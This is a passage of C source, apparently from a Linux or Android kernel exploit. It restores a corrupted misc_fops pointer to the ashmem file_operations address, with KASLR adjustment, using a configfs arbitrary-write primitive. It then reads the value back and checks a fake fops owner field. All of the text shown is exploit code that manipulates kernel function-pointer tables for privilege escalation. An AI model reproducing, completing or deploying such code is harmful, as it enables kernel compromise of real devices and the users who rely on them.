    uint64_t original_fops_fail = data_addr(ASHMEM_FOPS);
    if (kaslr_done) {
      original_fops_fail = canon_addr(ASHMEM_FOPS);
    }
    cfi_restore_ret = configfs_write_once(
        fd, misc_fops, &original_fops_fail, sizeof(original_fops_fail));
    if (can_read_back &&
        cfi_restore_ret == (ssize_t)sizeof(original_fops_fail)) {
      uint64_t after_fail = 0;
      if (configfs_read_once(fd, misc_fops, &after_fail, sizeof(after_fail)) ==
          (ssize_t)sizeof(after_fail)) {
        fops_after = after_fail;
      }
    }
    fake_fops_owner_is_zero(fd);
  }
  SYSCHK(close(fd));
  return 0;
}
